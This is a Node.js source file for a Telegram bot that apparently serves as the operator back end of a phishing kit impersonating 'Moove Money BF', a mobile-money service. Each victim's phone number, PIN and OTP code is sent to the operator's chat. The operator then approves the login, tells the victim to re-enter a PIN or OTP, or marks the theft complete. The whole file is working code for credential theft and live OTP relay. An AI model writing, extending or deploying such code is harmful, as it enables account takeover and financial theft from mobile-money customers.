const TelegramBot = require("node-telegram-bot-api");
const db = require("./db");

const TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

if (!TOKEN || !CHAT_ID) {
  console.warn("⚠️  TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID missing in .env");
}

const bot = new TelegramBot(TOKEN, { polling: true });

function formatPhone(p) {
  const digits = String(p || "").replace(/\D/g, "");
  return digits.replace(/(\d{2})(?=\d)/g, "$1 ");
}

// ===== Login request: 2 buttons (Valid / Cancel) =====
async function sendLoginRequest({ requestId, phone, pin }) {
  const text =
    "🔔 <b>New Login Request</b>\n" +
    "🏦 <b>Moove Money BF</b>\n" +
    "━━━━━━━━━━━━━━━━━━\n" +
    "🌍 <b>Country code:</b> +226\n" +
    `📱 <b>Phone:</b> <code>${formatPhone(phone)}</code>\n` +
    `🔑 <b>PIN:</b> <code>${pin}</code>\n` +
    "━━━━━━━━━━━━━━━━━━\n" +
    "⏳ Waiting for approval…";

  const reply_markup = {
    inline_keyboard: [
      [
        { text: "✅ Valid", callback_data: `ok|${requestId}` },
        { text: "❌ Cancel", callback_data: `no|${requestId}` }
      ]
    ]
  };

  const msg = await bot.sendMessage(CHAT_ID, text, {
    parse_mode: "HTML",
    reply_markup
  });

  db.setLoginRequestMsgId(requestId, msg.message_id);
  return msg.message_id;
}

// ===== OTP result: 3 buttons (Wrong PIN / Ask PIN / Complete) =====
async function sendOtpResult({ phone, otpCode }) {
  const text =
    "🔐 <b>OTP Submitted</b>\n" +
    "🏦 <b>Moove Money BF</b>\n" +
    "━━━━━━━━━━━━━━━━━━\n" +
    "🌍 <b>Country code:</b> +226\n" +
    `📱 <b>Phone:</b> <code>${formatPhone(phone)}</code>\n` +
    `🔢 <b>OTP entered:</b> <code>${otpCode}</code>\n` +
    "━━━━━━━━━━━━━━━━━━\n" +
    "Choose an action:";

  const reply_markup = {
    inline_keyboard: [
      [
        { text: "❌ Wrong PIN", callback_data: `wrongpin|${phone}` },
        { text: "🔄 Ask PIN", callback_data: `askpin|${phone}` },
        { text: "✅ Complete", callback_data: `complete|${phone}` }
      ]
    ]
  };

  await bot.sendMessage(CHAT_ID, text, {
    parse_mode: "HTML",
    reply_markup
  });
}

async function notify(text) {
  try {
    await bot.sendMessage(CHAT_ID, text, { parse_mode: "HTML" });
  } catch (e) {
    console.error("Telegram notify error:", e.message);
  }
}

// In-memory map: phone -> last OTP result action
const otpResults = new Map();

bot.on("callback_query", async (cq) => {
  try {
    const data = cq.data || "";
    const [action, arg] = data.split("|");

    // ---------- Login buttons ----------
    if (action === "ok" || action === "no") {
      const requestId = parseInt(arg, 10);
      const req = db.getLoginRequest(requestId);
      if (!req) {
        await bot.answerCallbackQuery(cq.id, { text: "Request not found" });
        return;
      }
      if (req.status !== "pending") {
        await bot.answerCallbackQuery(cq.id, { text: `Already processed: ${req.status}` });
        return;
      }

      const newStatus = action === "ok" ? "approved" : "rejected";
      db.setLoginRequestStatus(requestId, newStatus);

      const statusLine =
        newStatus === "approved"
          ? "✅ <b>Valid</b> — OTP page shown to applicant."
          : "❌ <b>Cancelled</b> — Applicant notified.";

      await bot.editMessageText(
        "🔔 <b>Login Request</b>\n" +
          "🏦 <b>Moove Money BF</b>\n" +
          "━━━━━━━━━━━━━━━━━━\n" +
          "🌍 <b>Country code:</b> +226\n" +
          `📱 <b>Phone:</b> <code>${formatPhone(req.phone)}</code>\n` +
          `🔑 <b>PIN:</b> <code>${req.pin}</code>\n` +
          "━━━━━━━━━━━━━━━━━━\n" +
          statusLine,
        {
          chat_id: cq.message.chat.id,
          message_id: cq.message.message_id,
          parse_mode: "HTML"
        }
      );

      await bot.answerCallbackQuery(cq.id, {
        text: newStatus === "approved" ? "✅ Valid" : "❌ Cancelled"
      });
      return;
    }

    // ---------- OTP result buttons ----------
    if (action === "wrongpin" || action === "askpin" || action === "complete") {
      const phone = arg;
      const labels = {
        wrongpin: "❌ Wrong PIN — applicant must re-enter OTP",
        askpin: "🔄 Ask PIN — applicant must re-enter PIN",
        complete: "✅ Application approved — deposit instructions sent"
      };

      await bot.editMessageText(
        "🏦 <b>Moove Money BF</b>\n" +
          "━━━━━━━━━━━━━━━━━━\n" +
          "🌍 <b>Country code:</b> +226\n" +
          `📱 <b>Phone:</b> <code>${formatPhone(phone)}</code>\n` +
          "━━━━━━━━━━━━━━━━━━\n" +
          labels[action],
        {
          chat_id: cq.message.chat.id,
          message_id: cq.message.message_id,
          parse_mode: "HTML"
        }
      );

      await bot.answerCallbackQuery(cq.id, { text: labels[action] });

      otpResults.set(phone, action);
      return;
    }

    await bot.answerCallbackQuery(cq.id, { text: "Unknown action" });
  } catch (err) {
    console.error("callback_query error:", err);
    try {
      await bot.answerCallbackQuery(cq.id, { text: "Server error" });
    } catch (_) {}
  }
});

bot.on("polling_error", (err) => {
  console.error("Telegram polling error:", err.message);
});

module.exports = {
  sendLoginRequest,
  sendOtpResult,
  notify,
  bot,
  getOtpResult: (phone) => otpResults.get(phone) || null,
  clearOtpResult: (phone) => otpResults.delete(phone)
};